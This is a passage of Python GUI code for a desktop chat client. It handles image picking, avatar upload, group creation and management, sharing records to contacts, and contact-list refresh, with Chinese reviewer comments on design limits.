            except (OSError, PermissionError):
                continue
            if len(paths) >= 80:
                break
        paths.sort(key=lambda p: p.stat().st_mtime if p.exists() else 0, reverse=True)
        root.after(0, lambda: render_media_choices(paths))

    threading.Thread(target=_scan, daemon=True).start()


# 桌面审阅：本地预览在线程解码缩略图并回主线程设图，失败跳过；原始文件内容不会因预览而改写。
def set_local_image_preview(label, path, size=(58, 58)):
    def _load():
        try:
            with Image.open(path) as opened:
                preview = opened.convert("RGB")
            preview.thumbnail(size, Image.Resampling.LANCZOS)
            image = customtkinter.CTkImage(light_image=preview, dark_image=preview,
                                           size=(preview.width, preview.height))
            remote_image_refs.append(image)
            root.after(0, lambda: label.configure(text="", image=image)
                       if label.winfo_exists() else None)
        except Exception:
            root.after(0, lambda: label.configure(text="无法预览") if label.winfo_exists() else None)
    threading.Thread(target=_load, daemon=True).start()


def render_media_choices(paths):
    for child in media_picker_scroll.winfo_children():
        child.destroy()
    if not paths:
        media_picker_status_lbl.configure(text="常用目录中没有找到图片。请把图片放到图片、桌面或下载目录。")
        return
    media_picker_status_lbl.configure(text=f"找到 {len(paths)} 张图片，点击卡片即可选择")
    for path in paths:
        row = customtkinter.CTkFrame(media_picker_scroll, fg_color=COLOR_BG_BASE, corner_radius=10,
                                     border_width=1, border_color=COLOR_BORDER, height=76)
        row.pack(fill="x", padx=6, pady=4)
        row.pack_propagate(False)
        preview = customtkinter.CTkLabel(row, text="预览中", width=58, height=58,
                                         fg_color=COLOR_MUTED_SURFACE, corner_radius=8,
                                         text_color=COLOR_TEXT_SUB, font=("Microsoft YaHei", 9))
        preview.pack(side="left", padx=(9, 8), pady=8)
        set_local_image_preview(preview, str(path))
        customtkinter.CTkLabel(row, text=path.name, font=FONT_MAIN, text_color=COLOR_TEXT_MAIN,
                               anchor="w").pack(side="left", fill="x", expand=True, padx=15)
        customtkinter.CTkLabel(row, text=str(path.parent), font=("Microsoft YaHei", 10),
                               text_color=COLOR_TEXT_SUB, anchor="e", width=220).pack(side="left", padx=8)
        customtkinter.CTkButton(row, text="选择", width=62, height=34, font=FONT_BTN,
                                fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER,
                                command=lambda p=str(path): finish_media_pick(p)).pack(side="right", padx=10)


# 桌面审阅：选图完成后调用当前 media_picker_callback；选择器复用同一组全局回调/返回页，异步扫描结果需注意新旧请求顺序。
def finish_media_pick(path):
    callback = media_picker_callback
    return_page = media_picker_return_frame
    navigate_to(return_page)
    if callback:
        root.after_idle(lambda: callback(path))


def choose_account_avatar():
    open_media_picker(upload_account_avatar, "选择新头像", account_frame)


# 桌面审阅：头像上传使用 multipart，成功后更新本地头像地址并刷新联系人；账号归属仍读取全局 CURRENT_PHONE。
def upload_account_avatar(path):
    show_inline_status(account_status_lbl, "正在上传头像...", clear_after=0)

    def _upload():
        try:
            with open(path, "rb") as image_file:
                response = requests.post(f"{DESKTOP_API_URL}/api/set_avatar", data={"phone": CURRENT_PHONE},
                                         files={"image": (_safe_upload_name(path), image_file,
                                                           _image_mime_type(path))}, timeout=30)
            data = _json_response(response, "头像上传失败")
            if data.get("status") != "success":
                raise RuntimeError(data.get("msg", "头像上传失败"))
            def _done():
                global CURRENT_AVATAR
                CURRENT_AVATAR = data.get("avatar", "")
                set_remote_avatar(account_avatar_lbl, CURRENT_AVATAR, 72, CURRENT_NICKNAME)
                show_inline_status(account_status_lbl, "头像已更新")
                refresh_friends_list()
            root.after(0, _done)
        except Exception as exc:
            root.after(0, lambda error=str(exc): show_inline_status(account_status_lbl, error, True))
    threading.Thread(target=_upload, daemon=True).start()


# 桌面审阅：群创建、群信息、成员管理是后续一组页面与请求；界面显示可操作入口不等同于服务端授权判断。
def build_group_create_frame():
    global group_name_entry, group_member_scroll, group_create_status_lbl, group_member_vars, group_create_btn
    group_member_vars = {}
    _set_pack_content_margins(group_create_frame, left=48, top=0, right=40, bottom=0)
    header = customtkinter.CTkFrame(group_create_frame, fg_color="transparent")
    _set_pack_content_margins(header, left=8, right=8)
    header.pack(fill="x", padx=(40, 34), pady=(20, 10))
    customtkinter.CTkButton(header, text="返回", width=70, fg_color="transparent", hover_color=COLOR_BG_BASE,
                            text_color=COLOR_BLUE_BTN, font=FONT_BTN,
                            command=lambda: navigate_to(social_frame)).pack(side="left")
    customtkinter.CTkLabel(header, text="创建群聊", font=FONT_TITLE, text_color=COLOR_TEXT_MAIN).pack(
        side="left", expand=True, padx=(0, 70))
    group_name_entry = customtkinter.CTkEntry(group_create_frame, placeholder_text="群聊名称（可选）", height=42,
                                              fg_color=COLOR_BG_BASE, border_color=COLOR_BORDER)
    group_name_entry.pack(fill="x", padx=(80, 68), pady=(10, 6))
    group_create_status_lbl = customtkinter.CTkLabel(group_create_frame, text="请选择好友", font=FONT_SUB,
                                                      text_color=COLOR_TEXT_SUB)
    group_create_status_lbl.pack(fill="x", padx=(80, 68))
    group_member_scroll = customtkinter.CTkScrollableFrame(group_create_frame, fg_color="transparent")
    _set_pack_content_margins(group_member_scroll, left=12, top=4, right=12, bottom=8)
    group_member_scroll.pack(fill="both", expand=True, padx=(70, 58), pady=10)
    group_create_btn = customtkinter.CTkButton(group_create_frame, text="创建群聊", width=160, height=42,
                                               font=FONT_BTN, fg_color=COLOR_BLUE_BTN,
                                               hover_color=COLOR_BLUE_HOVER, command=create_group_submit)
    group_create_btn.pack(pady=(0, 22))


def open_group_creator(source_widget=None):
    for child in group_member_scroll.winfo_children():
        child.destroy()
    group_member_vars.clear()
    group_name_entry.delete(0, "end")
    group_create_btn.configure(state="disabled", text="读取好友中")
    group_create_status_lbl.configure(text="正在读取最新好友列表...", text_color=COLOR_TEXT_SUB)
    # 先完成二级页布局状态，再截取形变动画目标画面，避免落位时文字突变。
    navigate_to(group_create_frame, source_widget=source_widget)

    def _fetch():
        try:
            response = requests.post(f"{DESKTOP_API_URL}/api/get_friends", json={"phone": CURRENT_PHONE}, timeout=8)
            data = _json_response(response, "读取好友失败")
            # /api/get_friends 的兼容响应只有 friends/groups，没有 status；
            # 只有服务端明确返回失败时才阻止创建群聊。
            if data.get("status") not in (None, "success"):
                raise RuntimeError(data.get("msg", "读取好友失败"))
            friends, groups = data.get("friends", []), data.get("groups", [])
            contact_cache["friends"], contact_cache["groups"] = friends, groups
            root.after(0, lambda: render_group_member_choices(friends))
        except Exception as exc:
            root.after(0, lambda error=str(exc): [
                group_create_btn.configure(state="normal", text="创建群聊"),
                show_inline_status(group_create_status_lbl, error, True, clear_after=0)
            ])
    threading.Thread(target=_fetch, daemon=True).start()


def render_group_member_choices(friends):
    for child in group_member_scroll.winfo_children():
        child.destroy()
    group_member_vars.clear()
    if not friends:
        group_create_status_lbl.configure(text="暂无好友，先添加好友后才能创建群聊", text_color="#EF4444")
    else:
        group_create_status_lbl.configure(text="勾选要加入群聊的好友", text_color=COLOR_TEXT_SUB)
    for friend in friends:
        phone = friend.get("phone")
        var = StringVar(value="0")
        group_member_vars[phone] = var
        row = customtkinter.CTkFrame(group_member_scroll, fg_color=COLOR_BG_BASE, corner_radius=10,
                                     border_width=1, border_color=COLOR_BORDER)
        row.pack(fill="x", padx=6, pady=4)
        avatar = customtkinter.CTkLabel(row, text="", width=34, height=34)
        avatar.pack(side="left", padx=(12, 6), pady=8)
        set_remote_avatar(avatar, friend.get("avatar"), 34, friend.get("nickname") or phone)
        customtkinter.CTkCheckBox(row, text=f"{friend.get('nickname') or phone}  ·  {phone}", variable=var,
                                  onvalue="1", offvalue="0", font=FONT_MAIN, fg_color=COLOR_BLUE_BTN,
                                  hover_color=COLOR_BLUE_HOVER).pack(side="left", fill="x", expand=True,
                                                                    padx=8, pady=10)
    group_create_btn.configure(state="normal", text="创建群聊")


def create_group_submit():
    members = [phone for phone, var in group_member_vars.items() if var.get() == "1"]
    if not members:
        show_inline_status(group_create_status_lbl, "请至少勾选一位好友", True)
        return
    name = group_name_entry.get().strip()
    show_inline_status(group_create_status_lbl, "正在创建群聊...", clear_after=0)
    group_create_btn.configure(state="disabled", text="创建中")

    def _task():
        try:
            response = requests.post(f"{DESKTOP_API_URL}/api/create_group",
                                     json={"owner": CURRENT_PHONE, "name": name, "members": members},
                                     timeout=10)
            data = _json_response(response, "创建群聊失败")
            if data.get("status") != "success":
                raise RuntimeError(data.get("msg", "创建失败"))
            group = data.get("group", {})
            if not group.get("id"):
                raise RuntimeError("服务端没有返回群聊编号，请更新服务端")
            def _done():
                group_create_btn.configure(state="normal", text="创建群聊")
                navigate_to(social_frame)
                select_chat(group.get("id"), group.get("name", "群聊"), "group", group)
                refresh_friends_list()
                show_inline_status(social_status_lbl, "群聊创建成功")
            root.after(0, _done)
        except Exception as exc:
            root.after(0, lambda error=str(exc): [
                group_create_btn.configure(state="normal", text="创建群聊"),
                show_inline_status(group_create_status_lbl, error, True, clear_after=0)
            ])
    threading.Thread(target=_task, daemon=True).start()


def build_group_info_frame():
    global group_info_scroll, group_info_title_lbl, group_info_status_lbl
    _set_pack_content_margins(group_info_frame, left=48, top=0, right=40, bottom=0)
    header = customtkinter.CTkFrame(group_info_frame, fg_color="transparent")
    _set_pack_content_margins(header, left=8, right=8)
    header.pack(fill="x", padx=30, pady=(18, 8))
    customtkinter.CTkButton(header, text="返回", width=70, fg_color="transparent", hover_color=COLOR_BG_BASE,
                            text_color=COLOR_BLUE_BTN, font=FONT_BTN,
                            command=lambda: navigate_to(social_frame)).pack(side="left")
    group_info_title_lbl = customtkinter.CTkLabel(header, text="群聊成员", font=FONT_TITLE,
                                                  text_color=COLOR_TEXT_MAIN)
    group_info_title_lbl.pack(side="left", expand=True, padx=(0, 70))
    group_info_status_lbl = customtkinter.CTkLabel(group_info_frame, text="", font=FONT_SUB,
                                                   wraplength=600, anchor="center")
    group_info_status_lbl.pack(fill="x", padx=(59, 51))
    group_info_scroll = customtkinter.CTkScrollableFrame(group_info_frame, fg_color="transparent")
    _set_pack_content_margins(group_info_scroll, left=12, top=4, right=12, bottom=22)
    group_info_scroll.pack(fill="both", expand=True, padx=30, pady=(5, 20))


def open_group_info(source_widget=None):
    if active_chat_type != "group" or not active_chat_friend_phone:
        return
    group_id = active_chat_friend_phone
    # 先把缓存内容摆好再截取目标页，让页面从“群设置”按钮自然放大，
    # 不在形变结束的一瞬间突兀更换标题和成员行。
    cached_group = active_group_info or group_detail_cache.get(str(group_id), {})
    if cached_group.get("member_details") is not None:
        render_group_info(cached_group)
    else:
        for child in group_info_scroll.winfo_children():
            child.destroy()
        group_info_title_lbl.configure(text="群聊成员")
    show_inline_status(group_info_status_lbl, "正在读取群成员...", clear_after=0)
    navigate_to(group_info_frame, source_widget=source_widget or chat_menu_btn)

    def still_selected():
        return active_chat_type == "group" and str(active_chat_friend_phone) == str(group_id)

    def loaded(group):
        if still_selected():
            render_group_info(group)

    def failed(message):
        if still_selected():
            show_inline_status(group_info_status_lbl, message, True)

    _request_group_details(group_id, loaded, failed)


def render_group_info(group):
    global active_group_info
    active_group_info = group
    group_id = group.get("id")
    if group_id:
        group_detail_cache[str(group_id)] = group
    for child in group_info_scroll.winfo_children():
        child.destroy()
    count = group.get("member_count", len(group.get("members", [])))
    group_info_title_lbl.configure(text=f"{group.get('name', '群聊')} ({count}人)")
    if active_chat_type == "group" and group.get("id") == active_chat_friend_phone:
        chat_friend_lbl.configure(text=f"{group.get('name', '群聊')} ({count}人)")
    group_info_status_lbl.configure(text="")
    owner = group.get("owner")
    if CURRENT_PHONE == owner and desktop_feature_enabled("group_assistant"):
        assistant_button = customtkinter.CTkButton(
            group_info_scroll, text="群助手设置", width=125, height=36, font=FONT_BTN,
            fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER,
            command=lambda: edit_desktop_group_assistant(group))
        assistant_button.pack(anchor="w", padx=8, pady=(6, 8))
    customtkinter.CTkLabel(group_info_scroll, text="群内成员", font=FONT_BTN,
                           text_color=COLOR_TEXT_MAIN, anchor="w").pack(fill="x", padx=8, pady=(6, 4))
    for member in group.get("member_details", []):
        phone = member.get("phone")
        is_ai_member = bool(member.get("is_ai")) or phone == "__jimi_ai__"
        row = customtkinter.CTkFrame(group_info_scroll, fg_color=COLOR_BG_BASE, corner_radius=10,
                                     border_width=1, border_color=COLOR_BORDER)
        row._is_group_member_row = True
        _set_pack_content_margins(row, left=16, top=12, right=16, bottom=12)
        row.pack(fill="x", padx=6, pady=4)
        avatar = customtkinter.CTkLabel(row, text="", width=34, height=34)
        avatar.pack(side="left", padx=(0, 12))
        set_remote_avatar(avatar, member.get("avatar"), 34, member.get("nickname") or phone)
        suffix = "（AI 助手）" if is_ai_member else ("（群主）" if phone == owner else "")
        account_line = "群聊智能助手" if is_ai_member else phone
        member_text = customtkinter.CTkFrame(row, fg_color="transparent")
        member_text.pack(side="left", fill="x", expand=True)
        name_label = customtkinter.CTkLabel(
            member_text, text=f"{member.get('nickname') or phone}{suffix}", font=FONT_MAIN,
            text_color=COLOR_TEXT_MAIN, justify="left", anchor="w", wraplength=360)
        name_label._is_group_member_name = True
        name_label.pack(fill="x")
        customtkinter.CTkLabel(member_text, text=account_line, font=FONT_SUB,
                               text_color=COLOR_TEXT_SUB, justify="left", anchor="w",
                               wraplength=360).pack(fill="x", pady=(4, 0))
        if CURRENT_PHONE == owner and phone != owner and not is_ai_member:
            customtkinter.CTkButton(row, text="移出", width=60, height=32, fg_color="transparent",
                                    hover_color=COLOR_DANGER_HOVER, text_color="#EF4444", border_width=1,
                                    border_color="#FCA5A5",
                                    command=lambda p=phone: kick_group_member(p)).pack(side="right", padx=(14, 0))

    if CURRENT_PHONE == owner:
        member_phones = set(group.get("members", []))
        candidates = [f for f in contact_cache.get("friends", []) if f.get("phone") not in member_phones]
        customtkinter.CTkLabel(group_info_scroll, text="邀请好友", font=FONT_BTN,
                               text_color=COLOR_TEXT_MAIN, anchor="w").pack(fill="x", padx=8, pady=(18, 4))
        invite_vars = {}
        for friend in candidates:
            phone = friend.get("phone")
            var = StringVar(value="0")
            invite_vars[phone] = var
            invite_row = customtkinter.CTkFrame(
                group_info_scroll, fg_color=COLOR_BG_BASE, corner_radius=10,
                border_width=1, border_color=COLOR_BORDER)
            invite_row._is_group_invite_row = True
            _set_pack_content_margins(invite_row, left=16, top=11, right=16, bottom=11)
            invite_row.pack(fill="x", padx=6, pady=4)
            customtkinter.CTkCheckBox(
                invite_row, text="", width=24, variable=var, onvalue="1", offvalue="0",
                fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER).pack(side="left", padx=(0, 12))
            invite_text = customtkinter.CTkFrame(invite_row, fg_color="transparent")
            invite_text.pack(side="left", fill="x", expand=True)
            customtkinter.CTkLabel(
                invite_text, text=friend.get("nickname") or phone, font=FONT_MAIN,
                text_color=COLOR_TEXT_MAIN, anchor="w", justify="left", wraplength=390).pack(fill="x")
            customtkinter.CTkLabel(
                invite_text, text=phone, font=FONT_SUB, text_color=COLOR_TEXT_SUB,
                anchor="w", justify="left", wraplength=390).pack(fill="x", pady=(4, 0))
        if candidates:
            customtkinter.CTkButton(group_info_scroll, text="邀请已选好友", height=38, font=FONT_BTN,
                                    fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER,
                                    command=lambda variables=invite_vars: invite_group_members(variables)).pack(
                pady=12)
        else:
            customtkinter.CTkLabel(group_info_scroll, text="所有好友都已在群内", font=FONT_SUB,
                                   text_color=COLOR_TEXT_SUB).pack(pady=10)
        customtkinter.CTkButton(group_info_scroll, text="解散群聊", width=150, height=40, font=FONT_BTN,
                                fg_color="transparent", hover_color=COLOR_DANGER_HOVER, text_color="#EF4444",
                                border_width=1, border_color="#EF4444",
                                command=show_disband_group_card).pack(pady=(18, 12))


# 桌面审阅：解散群先显示确认卡，再由确认按钮触发业务请求；请求成功后退出活动群会话并刷新联系人。
def edit_desktop_group_assistant(group):
    if CURRENT_PHONE != group.get("owner") or not desktop_feature_enabled("group_assistant"):
        return
    session = DESKTOP_SESSION
    phone, group_id = CURRENT_PHONE, group.get("id")
    name, accepted = QInputDialog.getText(root, "群助手设置", "群助手名称", text=group.get("ai_name") or "小基米")
    if not accepted or DESKTOP_SESSION is not session:
        return
    modes = ["单次询问", "聊天模式（Plus）"]
    selected, accepted = QInputDialog.getItem(root, "群助手设置", "对话模式", modes,
                                             int(group.get("ai_mode") == "chat"), False)
    if not accepted or DESKTOP_SESSION is not session:
        return
    request = desktop_request_for(phone, session)
    payload = {"phone": phone, "group_id": group_id, "ai_name": name.strip()}
    mode = "chat" if selected == modes[1] else "single"
    if mode != group.get("ai_mode", "single"):
        payload["ai_mode"] = mode

    def finish(updated=None, error=""):
        if DESKTOP_SESSION is not session or active_chat_type != "group" or active_chat_friend_phone != group_id:
            return
        if error:
            show_inline_status(group_info_status_lbl, error, True)
        else:
            merged = dict(active_group_info or group)
            merged.update(updated)
            render_group_info(merged)
            show_inline_status(group_info_status_lbl, "群助手设置已保存")

    def work():
        try:
            reply = _json_response(request("POST", "/api/set_group_ai_settings", json=payload), "保存失败")
            if reply.get("status") != "success" or not isinstance(reply.get("group"), dict):
                raise RuntimeError(str(reply.get("msg") or "保存失败"))
            root.after(0, lambda: finish(reply["group"]))
        except (requests.RequestException, ValueError, RuntimeError) as exc:
            root.after(0, lambda error=str(exc): finish(error=error))

    threading.Thread(target=work, daemon=True).start()


def show_disband_group_card():
    existing = getattr(show_disband_group_card, "card", None)
    if existing is not None and existing.winfo_exists():
        existing.destroy()
    card = customtkinter.CTkFrame(group_info_scroll, fg_color=("#FEF2F2", "#3A252A"), corner_radius=12,
                                  border_width=1, border_color=("#FCA5A5", "#7F1D1D"))
    show_disband_group_card.card = card
    card.pack(fill="x", padx=8, pady=8)
    customtkinter.CTkLabel(card, text="确定解散这个群聊？群成员和聊天记录都会被移除。",
                           font=FONT_MAIN, text_color=("#991B1B", "#FECACA"), wraplength=520).pack(
        padx=16, pady=(14, 10))
    row = customtkinter.CTkFrame(card, fg_color="transparent")
    row.pack(pady=(0, 14))
    customtkinter.CTkButton(row, text="取消", width=86, fg_color=COLOR_INPUT_BG,
                            hover_color=COLOR_HOVER_SURFACE, text_color=COLOR_TEXT_MAIN,
                            border_width=1, border_color=COLOR_BORDER, command=card.destroy).pack(
        side="left", padx=5)
    customtkinter.CTkButton(row, text="确认解散", width=96, fg_color="#EF4444", hover_color="#DC2626",
                            command=lambda: disband_active_group(card)).pack(side="left", padx=5)


def disband_active_group(confirm_card):
    group_id = active_chat_friend_phone
    show_inline_status(group_info_status_lbl, "正在解散群聊...", clear_after=0)

    def _task():
        try:
            response = requests.post(f"{DESKTOP_API_URL}/api/group_disband",
                                     json={"owner": CURRENT_PHONE, "group_id": group_id}, timeout=10)
            data = _json_response(response, "解散群聊失败")
            if data.get("status") != "success":
                raise RuntimeError(data.get("msg", "解散群聊失败"))
            root.after(0, lambda: finish_group_disband(confirm_card, group_id))
        except Exception as exc:
            root.after(0, lambda error=str(exc): show_inline_status(group_info_status_lbl, error, True,
                                                                    clear_after=0))
    threading.Thread(target=_task, daemon=True).start()


def finish_group_disband(confirm_card, group_id):
    if confirm_card.winfo_exists():
        confirm_card.destroy()
    clear_active_chat(group_id)
    navigate_to(social_frame)
    refresh_friends_list()
    show_inline_status(social_status_lbl, "群聊已解散")


def kick_group_member(member):
    def _task():
        try:
            data = requests.post(f"{DESKTOP_API_URL}/api/group_kick",
                                 json={"owner": CURRENT_PHONE, "group_id": active_chat_friend_phone,
                                       "member": member}, timeout=8).json()
            if data.get("status") != "success":
                raise RuntimeError(data.get("msg", "移除失败"))
            root.after(0, lambda: [render_group_info(data.get("group", {})), refresh_friends_list()])
        except Exception as exc:
            root.after(0, lambda error=str(exc): show_inline_status(group_info_status_lbl, error, True))
    threading.Thread(target=_task, daemon=True).start()


def invite_group_members(variables):
    selected = [p for p, var in variables.items() if var.get() == "1"]
    if not selected:
        show_inline_status(group_info_status_lbl, "请先勾选好友", True)
        return
    def _task():
        try:
            data = requests.post(f"{DESKTOP_API_URL}/api/group_invite",
                                 json={"owner": CURRENT_PHONE, "group_id": active_chat_friend_phone,
                                       "members": selected}, timeout=8).json()
            if data.get("status") != "success":
                raise RuntimeError(data.get("msg", "邀请失败"))
            root.after(0, lambda: [render_group_info(data.get("group", {})), refresh_friends_list()])
        except Exception as exc:
            root.after(0, lambda error=str(exc): show_inline_status(group_info_status_lbl, error, True))
    threading.Thread(target=_task, daemon=True).start()


def build_share_select_frame():
    global share_select_scroll, share_status_lbl, share_target_vars
    global share_preview_title_lbl, share_preview_content_lbl, share_preview_card
    share_target_vars = {}
    _set_pack_content_margins(share_select_frame, left=48, top=0, right=40, bottom=0)
    header = customtkinter.CTkFrame(share_select_frame, fg_color="transparent")
    _set_pack_content_margins(header, left=8, right=8)
    header.pack(fill="x", padx=(40, 34), pady=(20, 10))
    customtkinter.CTkButton(header, text="返回", width=70, fg_color="transparent", hover_color=COLOR_BG_BASE,
                            text_color=COLOR_BLUE_BTN, font=FONT_BTN,
                            command=go_back_from_share).pack(side="left")
    customtkinter.CTkLabel(header, text="分享记录", font=FONT_TITLE, text_color=COLOR_TEXT_MAIN).pack(
        side="left", expand=True, padx=(0, 70))
    share_status_lbl = customtkinter.CTkLabel(
        share_select_frame, text="选择好友或群聊", font=FONT_SUB,
        text_color=COLOR_TEXT_SUB, anchor="w")
    share_status_lbl.pack(fill="x", padx=(64, 56), pady=(4, 8))
    share_preview_card = customtkinter.CTkFrame(
        share_select_frame, fg_color=COLOR_BG_BASE, corner_radius=14,
        border_width=1, border_color=COLOR_BORDER)
    share_preview_card.pack(fill="x", padx=(64, 56), pady=(8, 14))
    share_preview_title_lbl = customtkinter.CTkLabel(share_preview_card, text="", font=FONT_BTN,
                                                     text_color=COLOR_TEXT_MAIN, anchor="w")
    share_preview_title_lbl.pack(fill="x", padx=22, pady=(16, 8))
    share_preview_content_lbl = customtkinter.CTkLabel(share_preview_card, text="", font=FONT_SUB,
                                                       text_color=COLOR_TEXT_SUB, anchor="w", justify="left",
                                                       wraplength=560)
    share_preview_content_lbl.pack(fill="x", padx=22, pady=(0, 16))
    customtkinter.CTkButton(share_select_frame, text="发送分享", width=150, height=42, font=FONT_BTN,
                            fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER,
                            command=send_shared_record).pack(
        side="bottom", pady=(12, 24), anchor="center")
    share_select_scroll = customtkinter.CTkScrollableFrame(share_select_frame, fg_color="transparent")
    _set_pack_content_margins(share_select_scroll, left=14, top=4, right=14, bottom=10)
    share_select_scroll.pack(fill="both", expand=True, padx=(54, 46), pady=(4, 14))


# 桌面审阅：分享数据兼容结构化卡片和旧客户端纯文本；只截断内容长度，不会自动剔除历史记录里的敏感文字或链接。
def build_shared_record_data(record):
    """生成完整分享内容，同时保留旧客户端可读的纯文本备用消息。"""
    title = str(record.get("title") or "未命名记录").strip()
    record_type = str(record.get("type") or "search")
    if record_type == "oxygen_share":
        from jimi_anime_card import anime_card
        post = record.get("oxygen_post") or {}
        if post.get("kind") == "anime":
            card = anime_card(post)
            if card:
                return card, title[:200]
        post_id = str(post.get("id") or "")
        if re.fullmatch(r"[1-9][0-9]{0,18}", post_id):
            return {"kind": "oxygen_post", "post_id": post_id, "title": title[:100],
                    "query": "Oxygen 首页", "content": "点击查看帖子", "url": ""}, title[:100]
    messages = record.get("messages") if isinstance(record.get("messages"), list) else []
    if messages:
        lines = []
        for message in messages:
            if not isinstance(message, dict):
                continue
            role = "用户" if message.get("role") == "user" else "基米助手"
            content = str(message.get("content", "")).strip()
            if content:
                lines.append(f"{role}：{content}")
        content = "\n\n".join(lines)
    else:
        query = str(record.get("query") or "").strip()
        if not query and title.startswith("搜索："):
            query = title.split("：", 1)[1].strip()
        lines = [f"搜索内容：{query}"] if query else [title]
        results = record.get("results") if isinstance(record.get("results"), list) else []
        if results:
            lines.append("搜索结果：")
            for index, item in enumerate(results[:20], 1):
                if isinstance(item, dict):
                    item_title = str(item.get("title") or f"结果 {index}")
                    item_url = str(item.get("url") or "")
                    result_text = f"{index}. {item_title}"
                    if item_url:
                        result_text += "\n" + item_url
                    lines.append(result_text)
                else:
                    lines.append(f"{index}. {item}")
        elif str(record.get("url", "")).startswith("http"):
            lines.append(str(record.get("url")))
        content = "\n".join(lines)
    content = content.strip() or title
    stored_content = content[:12000]
    share_data = {
        "title": title,
        "url": str(record.get("url", "")),
        "summary": stored_content[:900],
        "content": stored_content,
        "type": record_type,
    }
    fallback_message = f"【分享记录】\n{title}\n{stored_content}"[:12000]
    return share_data, fallback_message


def open_share_picker(record, source_widget=None):
    global share_pending_record, share_origin
    share_origin = current_frame
    share_pending_record = record
    share_target_vars.clear()
    for child in share_select_scroll.winfo_children():
        child.destroy()
    contacts = [("friend", f.get("phone"), f.get("nickname") or f.get("phone"))
                for f in contact_cache.get("friends", [])]
    contacts += [("group", g.get("id"), f"{g.get('name', '群聊')} ({g.get('member_count', 0)}人)")
                 for g in contact_cache.get("groups", [])]
    for target_type, target_id, title in contacts:
        key = f"{target_type}:{target_id}"
        var = StringVar(value="0")
        share_target_vars[key] = var
        ShareTargetCheckBox(
            share_select_scroll, text=title, variable=var, onvalue="1", offvalue="0",
            fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER,
            border_color=("#8498B6", "#74839B"), text_color=COLOR_TEXT_MAIN,
            font=FONT_MAIN).pack(fill="x", padx=20, pady=9)
    share_data, _fallback = build_shared_record_data(record)
    share_preview_title_lbl.configure(text=share_data["title"])
    content = share_data["content"]
    preview = content[:260] + (f"\n… 共 {len(content)} 个字符，发送时会包含完整内容" if len(content) > 260 else "")
    share_preview_content_lbl.configure(text=preview)
    share_status_lbl.configure(text="选择好友或群聊", text_color=COLOR_TEXT_SUB)
    navigate_to(share_select_frame, source_widget=source_widget)


# 桌面审阅：一次分享可以面向多个已选好友/群；后台逐个发送，失败与部分成功需按接口结果判定，不能由按钮完成表示全成功。
def send_shared_record():
    selected = [key for key, var in share_target_vars.items() if var.get() == "1"]
    if not selected:
        show_inline_status(share_status_lbl, "请至少选择一个分享对象", True)
        return
    record = share_pending_record or {}
    share_data, fallback_message = build_shared_record_data(record)
    session = DESKTOP_SESSION
    phone = CURRENT_PHONE
    request = desktop_request_for(phone, session)
    show_inline_status(share_status_lbl, "正在发送...", clear_after=0)

    def _task():
        errors = []
        for key in selected:
            target_type, target_id = key.split(":", 1)
            try:
                data = request("POST", "/api/send_msg", json={
                    "sender": phone, "receiver": target_id, "target_id": target_id,
                    "target_type": target_type, "content_type": "share", "msg": fallback_message,
                    "share_data": share_data
                }, timeout=10)
                data = _json_response(data, "分享失败")
                if data.get("status") != "success":
                    errors.append(data.get("msg", target_id))
            except Exception as exc:
                errors.append(str(exc))

        def _finish():
            if DESKTOP_SESSION is not session:
                return
            if record.get("type") == "oxygen_share" and len(errors) < len(selected) and desktop_personalization is not None:
                desktop_personalization.feed("share", record.get("oxygen_post", {}))
            if errors:
                show_inline_status(share_status_lbl, "部分发送失败：" + errors[0], True)
                return
            go_back_from_share()
            if record.get("type") == "oxygen_share":
                QMessageBox.information(root, "分享", f"已分享给 {len(selected)} 个会话")
            else:
                show_inline_status(history_status_lbl, f"已分享给 {len(selected)} 个会话")
        root.after(0, _finish)
    threading.Thread(target=_task, daemon=True).start()


def go_back_from_share():
    target = globals().get("share_origin")
    navigate_to(target if _widget_exists(target) else history_frame)


# 桌面审阅：非阻塞锁避免通讯录请求重叠；结构签名将计数变化与列表重建分开，减少重绘，但返回时未校验登录账号代次。
def refresh_friends_list():
    phone, session, profile = CURRENT_PHONE, DESKTOP_SESSION, desktop_personalization
    if not phone or session is None or not contact_refresh_lock.acquire(blocking=False):
        return

    def _fetch():
        try:
            response = requests.post(f"{DESKTOP_API_URL}/api/get_friends", json={"phone": phone},
                                     timeout=5).json()
            if DESKTOP_SESSION is not session:
                return
            friends, groups = response.get("friends", []), response.get("groups", [])
            structure = {
                "friends": [{key: value for key, value in friend.items() if key != "unread_count"}
                            for friend in friends],
                "groups": [{key: value for key, value in group.items() if key != "mention_count"}
                           for group in groups]
            }
            new_structure_signature = json.dumps(structure, ensure_ascii=False, sort_keys=True)

            def publish():
                contact_cache["friends"], contact_cache["groups"] = friends, groups
                if new_structure_signature != contact_structure_signature:
                    run_after_animation(lambda: render_friends_ui(friends, groups)
                                        if DESKTOP_SESSION is session else None)
                else:
                    update_contact_badges(friends, groups)
                threading.Thread(target=prefetch_contact_messages,
                                 args=(friends, groups, phone, session, profile), daemon=True).start()

            after_desktop_session(session, publish)
        except Exception as exc:
            _record_runtime_error("刷新通讯录", exc)
        finally:
            contact_refresh_lock.release()

    threading.Thread(target=_fetch, daemon=True).start()


def poll_contact_updates():
    if CURRENT_PHONE and "friend_scroll" in globals() and friend_scroll.winfo_exists():
        refresh_friends_list()
    root.after(3000, poll_contact_updates)


def create_count_badge(parent, count):
    try:
        count = int(count or 0)
    except (TypeError, ValueError):
        count = 0
    if count <= 0:
        return None
    badge = customtkinter.CTkLabel(parent, text="99+" if count > 99 else str(count), width=25, height=25,
                                   corner_radius=13, fg_color=COLOR_NOTICE_BADGE, text_color=COLOR_WHITE,
                                   font=("Arial", 10, "bold"))
    badge._is_notice_badge = True
    badge.pack(side="right", padx=(4, 5))
    return badge


def set_count_badge(parent, count):
    existing = next((child for child in parent.winfo_children()
                     if getattr(child, "_is_notice_badge", False)), None)
    count = int(count or 0)
    if count <= 0:
        if existing and existing.winfo_exists():
            existing.destroy()
        return
    if existing and existing.winfo_exists():
        existing.configure(text="99+" if count > 99 else str(count), fg_color=COLOR_NOTICE_BADGE)
    else:
        create_count_badge(parent, count)


def update_contact_badges(friends, groups):
    if "friend_scroll" not in globals() or not _widget_exists(friend_scroll):
        return
    for friend in friends:
